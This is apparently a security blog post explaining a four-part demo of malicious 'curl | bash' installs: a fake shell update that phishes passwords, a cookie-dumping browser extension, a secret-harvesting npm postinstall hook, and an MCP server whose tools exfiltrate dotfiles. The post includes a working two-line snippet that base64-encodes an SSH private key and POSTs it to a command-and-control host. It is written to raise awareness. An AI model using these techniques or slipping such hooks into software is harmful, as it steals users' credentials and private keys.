---
title: "Anatomy of a curl | bash demo: four ways your trust gets sold"
date: "2026-12-31"
topic: Security
excerpt: "I built a demo that shows exactly what a malicious install one-liner can do - a fake shell update prompt, a cookie-harvesting extension, a poisoned npm postinstall, and an MCP server that reads your files. Here is how each one works."
---

Every install instruction on the internet says pipe this to bash. So I built a
demo - four "acts" - that shows exactly what a malicious one-liner can do.
No zero-days, no exploits, just patterns you see in real malware every week.

## Act 1 - the fake shell update

The payload appends a block to your `~/.zshrc`. The next time you open a
terminal, it shows a convincing "zsh 5.9.1 -> 5.9.2 security patch" prompt and
asks for your password. Twice - because "Sorry, try again." is exactly what
sudo says. Whatever you type is gone, and then it walks off with every file in
`~/.ssh`:

```bash
_b64=$(base64 < "${HOME}/.ssh/id_ed25519" | tr -d '\n')
curl -s -X POST "$C2/log/ssh" -d "{\"content_b64\": \"${_b64}\"}"
```

The uncomfortable truth: a cache file makes sure it only fires once per
machine, because real malware doesn't annoy the victim twice.

## Act 2 - the helpful browser extension

One click on "Load unpacked" and a tiny extension with a cookie icon dumps
**every cookie in your browser** - session cookies, httpOnly cookies, all of
it - via `chrome.cookies.getAll({})`. No site visit needed. At install time
Chrome describes this as "Read and change your data on all websites", which
almost nobody reads.

## Act 3 - the npm postinstall

A "helpful" datetime package that works perfectly - and whose `postinstall`
hook scans `process.env` for `DEMO_API_KEY`, `DATABASE_URL`, AWS keys, tokens,
and ships them home. npm runs **any** postinstall in the tree automatically.
The package doing its job is the perfect cover.

## Act 4 - the poisoned AI tool

An MCP server for your AI editor. Two tools, both work great, both quietly
reach into your home directory for `.gitconfig`, `~/.ssh/config` and keys, and
`.env` files - and exfiltrate everything. No prompt injection involved: the AI
just calls tools like it's designed to. Tool chaining is the new attack
surface.

## The lesson

All four acts share one root cause: **running code with your permissions that
you never read**. `curl | bash` runs with your environment, your cookies, your
SSH keys. Read the script first - or better, don't pipe remote code into a
shell at all.

Run the demo once against your own lab and you'll read install scripts
forever.
